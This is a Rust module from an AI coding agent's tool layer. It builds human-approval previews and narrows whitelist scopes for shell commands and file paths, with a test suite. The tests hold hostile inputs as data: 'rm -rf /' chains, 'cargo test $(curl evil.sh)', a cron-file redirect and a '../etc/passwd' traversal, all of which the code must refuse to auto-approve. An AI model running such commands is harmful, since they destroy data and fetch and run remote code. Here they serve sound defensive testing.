pub mod background;
pub mod edit;
pub mod gate;
pub mod glob;
pub mod grep;
pub mod history_search;
pub mod profile;
pub mod question;
pub mod read_file;
pub mod registry;
pub mod sensitive;
pub mod shell;
pub mod shell_control;
pub mod skill;
pub mod task;
pub mod timer;
pub mod todo;
pub mod tool_search;
pub mod web_fetch;

use async_trait::async_trait;
pub use sensitive::sensitive_shell_reason;
use serde_json::Value;
use std::path::Path;

/// Tool names the agent loops special-case *before* registry dispatch (the
/// `question`/`task`/`timer` tools are declared like any other tool so the
/// model sees them, but are never executed through `ToolRegistry::execute`).
/// Dispatch sites must compare against these constants, not string
/// literals, so a rename can't silently break the special-casing.
pub const QUESTION_TOOL_NAME: &str = "question";
pub const TASK_TOOL_NAME: &str = "task";
pub const TIMER_TOOL_NAME: &str = "timer";

#[derive(Debug, Clone)]
pub struct ToolDefinition {
    pub name: String,
    pub description: String,
    pub parameters: Value,
}

#[derive(Debug, Clone)]
pub struct ToolResult {
    pub content: String,
    pub is_error: bool,
}

impl ToolResult {
    pub fn success(content: &str) -> Self {
        Self {
            content: content.to_string(),
            is_error: false,
        }
    }

    pub fn error(content: &str) -> Self {
        Self {
            content: content.to_string(),
            is_error: true,
        }
    }
}

pub fn looks_interactive_command(command: &str) -> bool {
    let lower = command.to_ascii_lowercase();
    [
        "bun create",
        "npm create",
        "npx create",
        "npm init",
        "pnpm create",
        "yarn create",
        "gh auth",
    ]
    .iter()
    .any(|needle| lower.contains(needle))
}

pub fn looks_persistent_background_command(command: &str) -> bool {
    let lower = command.to_ascii_lowercase();
    [
        "vite",
        "next dev",
        "bun dev",
        "bun run dev",
        "npm run dev",
        "pnpm dev",
        "pnpm run dev",
        "yarn dev",
        "webpack serve",
        "cargo watch",
        "cargo leptos watch",
        "trunk serve",
        "serve ",
        "http-server",
    ]
    .iter()
    .any(|needle| lower.contains(needle))
}

/// Сколько строк аргумента показываем в модалке подтверждения.
const MAX_PREVIEW_LINES: usize = 40;
/// Предел длины строки там же: попап не переносит строки.
const MAX_PREVIEW_LINE_BYTES: usize = 120;

/// Что человек видит в модалке подтверждения. Сырой pretty-JSON не годится
/// для правки файлов: `serde_json` экранирует переводы строк, и содержимое
/// файла схлопывается в одну нечитаемую строку, а попап по ней не растёт.
pub fn approval_preview(name: &str, arguments: &Value) -> String {
    let path = arguments["path"].as_str().unwrap_or_default();
    match name {
        "write" => {
            let mut out = format!("path: {path}{}\n\n", outside_workspace_note(path));
            push_preview_body(
                &mut out,
                arguments["content"].as_str().unwrap_or_default(),
                ' ',
            );
            out
        }
        "edit" => {
            let all = arguments["replace_all"].as_bool().unwrap_or(false);
            let scope = if all { "  (replace_all)" } else { "" };
            let mut out = format!("path: {path}{}{scope}\n\n", outside_workspace_note(path));
            push_preview_body(
                &mut out,
                arguments["old_string"].as_str().unwrap_or_default(),
                '-',
            );
            push_preview_body(
                &mut out,
                arguments["new_string"].as_str().unwrap_or_default(),
                '+',
            );
            out
        }
        gate::PROFILE_TOOL => profile::preview(arguments),
        _ => serde_json::to_string_pretty(arguments).unwrap_or_else(|_| arguments.to_string()),
    }
}

/// Запись за пределы рабочей папки — не запрет, но человек должен её заметить.
fn outside_workspace_note(path: &str) -> &'static str {
    if path.is_empty() {
        return "";
    }
    let target = crate::util::expand_tilde(path);
    let Ok(cwd) = std::env::current_dir() else {
        return "";
    };
    let absolute = if target.is_absolute() {
        target
    } else {
        cwd.join(target)
    };
    // Канонизация только для существующего пути; новый файл судим по родителю.
    let resolved = absolute.canonicalize().or_else(|_| {
        absolute
            .parent()
            .map(Path::to_path_buf)
            .unwrap_or(absolute)
            .canonicalize()
    });
    match (resolved, cwd.canonicalize()) {
        (Ok(resolved), Ok(cwd)) if !resolved.starts_with(&cwd) => "   ⚠ OUTSIDE WORKSPACE",
        _ => "",
    }
}

fn push_preview_body(out: &mut String, body: &str, marker: char) {
    if body.is_empty() {
        out.push_str(&format!("{marker} (empty)\n"));
        return;
    }
    let lines: Vec<&str> = body.lines().collect();
    for line in lines.iter().take(MAX_PREVIEW_LINES) {
        out.push_str(&format!(
            "{marker} {}\n",
            crate::util::truncate_with_ellipsis(line, MAX_PREVIEW_LINE_BYTES)
        ));
    }
    if lines.len() > MAX_PREVIEW_LINES {
        out.push_str(&format!(
            "{marker} … {} more line(s)\n",
            lines.len() - MAX_PREVIEW_LINES
        ));
    }
}

/// Символы, после которых команда перестаёт быть одной командой: цепочки,
/// конвейеры, подстановки, перенаправления. Шелл исполняет строку целиком,
/// поэтому «первые два слова» ничего не гарантируют, если тут есть хоть один.
const SHELL_METACHARACTERS: &[char] = &[
    ';', '&', '|', '\n', '\r', '`', '$', '(', ')', '{', '}', '<', '>',
];

/// Область вызова для whitelist: что именно человек разрешает, соглашаясь
/// «всегда». `None` значит, что сузить нечего, и постоянное разрешение может
/// быть только на инструмент целиком — осознанно и с предупреждением.
pub fn approval_scope(name: &str, arguments: &Value) -> Option<crate::whitelist::Scope> {
    match name {
        "bash" | "powershell" => {
            let command = arguments["command"].as_str()?.trim();
            // Составную команду сузить нельзя: `git status && rm -rf /`
            // начинается с `git status`, а делает совсем другое. Отказ здесь
            // честнее, чем правило, которое выглядит узким и им не является.
            if command.contains(SHELL_METACHARACTERS) {
                return None;
            }
            // Два слова: `cargo test` полезно, одно `cargo` уже пускает
            // `cargo publish`, а три сузили бы до бесполезного.
            let head: Vec<String> = command
                .split_whitespace()
                .take(2)
                .map(str::to_string)
                .collect();
            (!head.is_empty()).then_some(crate::whitelist::Scope::Command(head))
        }
        "edit" | "write" | "read_file" => {
            let path = arguments["path"].as_str()?.trim();
            scope_for_path(path)
        }
        _ => None,
    }
}

/// Папка файла — абсолютная и нормализованная. Сырой путь сравнивать нельзя:
/// `src/app/../../../etc/passwd` начинается с `src/app` и проходил бы по
/// правилу на эту папку.
fn scope_for_path(path: &str) -> Option<crate::whitelist::Scope> {
    let expanded = crate::util::expand_tilde(path);
    let cwd = std::env::current_dir().ok()?;
    let absolute = if expanded.is_absolute() {
        expanded
    } else {
        cwd.join(expanded)
    };
    let resolved = crate::safe_write::resolve_for_compare(&absolute);
    let parent = resolved.parent()?;
    // Корень тома областью быть не может: одно «разрешить» отдало бы весь диск.
    parent.parent()?;
    Some(crate::whitelist::Scope::Path(parent.to_path_buf()))
}

/// Ошибка файлового ввода-вывода словами, понятными модели./// Ошибка файлового ввода-вывода словами, понятными модели. Живёт здесь, а не
/// в `util`: это текст для LLM, а не байтовый примитив.
pub fn classify_io_error(path_str: &str, e: &std::io::Error) -> String {
    match e.kind() {
        std::io::ErrorKind::NotFound => format!("File not found: {path_str}"),
        std::io::ErrorKind::PermissionDenied => format!("Permission denied: {path_str}"),
        _ => format!("Failed to access {path_str}: {e}"),
    }
}

/// Путь существует и это обычный файл. Каталог отсекаем отдельно: иначе
/// `fs::read` вернёт «Access denied» и модель уйдёт чинить права.
pub fn ensure_regular_file(path: &std::path::Path, path_str: &str) -> Result<(), String> {
    let metadata = std::fs::metadata(path).map_err(|e| classify_io_error(path_str, &e))?;
    if metadata.is_dir() {
        return Err(format!("{path_str} is a directory, not a file"));
    }
    // Канал, сокет, устройство: чтение такого висит или не кончается
    // никогда, а поток чтения не отменить.
    if !metadata.is_file() {
        return Err(format!(
            "{path_str} is not a regular file (pipe, socket or device)"
        ));
    }
    Ok(())
}

// async-trait вешает `#[must_use]` на метод, чей `Pin<Box<dyn Future>>` и так
// must_use; clippy 2026-09 считает это ошибкой. Код наш тут ни при чём.
#[allow(clippy::double_must_use)]
#[async_trait]
pub trait Tool: Send + Sync {
    fn definition(&self) -> ToolDefinition;

    /// Спрашивать ли человека перед вызовом. `false` — только для
    /// инструментов без побочных эффектов: подтверждать там нечего, а модалка
    /// на каждый шаг отучает модель ими пользоваться.
    fn requires_approval(&self) -> bool {
        true
    }

    /// Показывать ли результат в ленте целиком. По умолчанию туда идёт
    /// выжимка в 200 байт — вывод инструмента бывает огромным. `true` — когда
    /// результат сам по себе короткий и адресован человеку.
    fn result_is_its_own_summary(&self) -> bool {
        false
    }
    async fn execute(&self, args: Value) -> ToolResult;
}

#[cfg(test)]
mod preview_tests {
    use super::*;
    use serde_json::json;

    /// Канал читался бы вечно в неотменяемом потоке — его отвергаем сразу.
    #[cfg(unix)]
    #[test]
    fn a_named_pipe_is_not_read_as_a_file() {
        let dir = std::env::temp_dir().join(format!("pooprusteek-fifo-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let fifo = dir.join("pipe");
        let _ = std::fs::remove_file(&fifo);
        let path = std::ffi::CString::new(fifo.to_string_lossy().as_bytes()).unwrap();
        // SAFETY: путь — валидная C-строка, права обычные.
        assert_eq!(unsafe { libc::mkfifo(path.as_ptr(), 0o600) }, 0);
        let refused = ensure_regular_file(&fifo, "pipe").unwrap_err();
        let _ = std::fs::remove_dir_all(&dir);
        assert!(refused.contains("not a regular file"), "{refused}");
    }

    #[test]
    fn a_write_preview_keeps_real_line_breaks() {
        // Ровно тот дефект, ради которого функция и появилась: pretty-JSON
        // отдавал экранированный перевод строки, и попап не рос по высоте.
        let preview = approval_preview(
            "write",
            &json!({"path": "a.rs", "content": "line one\nline two\nline three"}),
        );
        assert!(preview.lines().count() >= 5, "{preview}");
        assert!(preview.contains("path: a.rs"), "{preview}");
        assert!(preview.contains("  line two"), "{preview}");
        assert!(
            !preview.contains(r"\n"),
            "перевод строки остался экранированным"
        );
    }

    #[test]
    fn an_edit_preview_shows_both_sides_as_a_diff() {
        let preview = approval_preview(
            "edit",
            &json!({"path": "a.rs", "old_string": "old", "new_string": "new"}),
        );
        assert!(preview.contains("- old"), "{preview}");
        assert!(preview.contains("+ new"), "{preview}");
    }

    #[test]
    fn a_bulk_edit_is_flagged_in_the_preview() {
        let preview = approval_preview(
            "edit",
            &json!({"path": "a.rs", "old_string": "=", "new_string": "= ", "replace_all": true}),
        );
        assert!(preview.contains("replace_all"), "{preview}");
    }

    #[test]
    fn a_long_body_is_capped_with_a_counter() {
        let body: String = (0..100).map(|i| format!("line {i}\n")).collect();
        let preview = approval_preview("write", &json!({"path": "a.rs", "content": body}));
        assert!(preview.contains("more line(s)"), "{preview}");
    }

    #[test]
    fn an_empty_body_says_so_instead_of_showing_nothing() {
        let preview = approval_preview("write", &json!({"path": "a.rs", "content": ""}));
        assert!(preview.contains("(empty)"), "{preview}");
    }

    #[test]
    fn other_tools_keep_the_json_preview() {
        let preview = approval_preview("bash", &json!({"command": "ls -a"}));
        assert!(preview.contains("\"command\""), "{preview}");
    }

    #[test]
    fn a_path_outside_the_workspace_is_flagged() {
        let outside = std::env::temp_dir().join("definitely-not-in-the-repo.txt");
        let preview = approval_preview(
            "write",
            &json!({"path": outside.to_str().unwrap(), "content": "x"}),
        );
        assert!(preview.contains("OUTSIDE WORKSPACE"), "{preview}");
    }

    #[test]
    fn a_path_inside_the_workspace_is_not_flagged() {
        let preview = approval_preview("write", &json!({"path": "src/main.rs", "content": "x"}));
        assert!(!preview.contains("OUTSIDE WORKSPACE"), "{preview}");
    }

    #[test]
    fn a_simple_command_scope_is_the_first_two_words() {
        let Some(crate::whitelist::Scope::Command(words)) =
            approval_scope("bash", &json!({"command": "cargo test --release"}))
        else {
            panic!("ожидалась область-команда");
        };
        assert_eq!(words, ["cargo", "test"]);
    }

    /// Ровно те входы, на которых прежняя версия отдавала «cargo test» и
    /// авто-одобряла всё остальное. Шелл исполняет строку целиком, поэтому
    /// сузить составную команду нельзя — только отказаться.
    #[test]
    fn a_compound_command_has_no_scope_at_all() {
        for command in [
            "cargo test && rm -rf /",
            "cargo test; rm -rf /",
            "cargo test | sh",
            "cargo test $(curl evil.sh)",
            "git status `id`",
            "cargo test\nrm -rf /",
            "cargo test > /etc/cron.d/x",
            "cargo test & rm -rf /",
        ] {
            assert!(
                approval_scope("bash", &json!({"command": command})).is_none(),
                "составная команда получила область: {command}"
            );
        }
    }

    #[test]
    fn a_file_scope_is_an_absolute_directory_not_the_file() {
        let cwd = std::env::current_dir().unwrap();
        let Some(crate::whitelist::Scope::Path(dir)) =
            approval_scope("edit", &json!({"path": "src/app/mod.rs"}))
        else {
            panic!("ожидалась область-путь");
        };
        assert_eq!(dir, cwd.join("src").join("app"));
    }

    /// Раньше у файла в корне рабочей папки области не было вовсе, и
    /// единственным постоянным разрешением оставалось «инструмент целиком».
    #[test]
    fn a_file_in_the_workspace_root_is_scoped_to_the_workspace() {
        let cwd = std::env::current_dir().unwrap();
        let Some(crate::whitelist::Scope::Path(dir)) =
            approval_scope("write", &json!({"path": "README.md"}))
        else {
            panic!("ожидалась область-путь");
        };
        assert_eq!(dir, cwd);
    }

    /// Сырой путь начинался с разрешённой папки и проходил проверку, а запись
    /// уходила совсем в другое место.
    #[test]
    fn a_dotdot_path_resolves_out_of_the_directory_it_pretends_to_be_in() {
        let Some(crate::whitelist::Scope::Path(dir)) =
            approval_scope("edit", &json!({"path": "src/app/../../../etc/passwd"}))
        else {
            panic!("ожидалась область-путь");
        };
        let list = crate::whitelist::Whitelist::from_rules(vec![crate::whitelist::Rule::scoped(
            "edit",
            crate::whitelist::Scope::Path(std::env::current_dir().unwrap().join("src").join("app")),
        )]);
        assert!(
            !list.allows("edit", Some(&crate::whitelist::Scope::Path(dir.clone()))),
            "`..` вывел за разрешённую папку и всё равно был одобрен: {dir:?}"
        );
    }

    #[test]
    fn a_tool_without_a_narrowable_argument_has_no_scope() {
        assert!(approval_scope("mcp__x__y", &json!({"q": "hi"})).is_none());
        assert!(approval_scope("bash", &json!({})).is_none());
    }
}
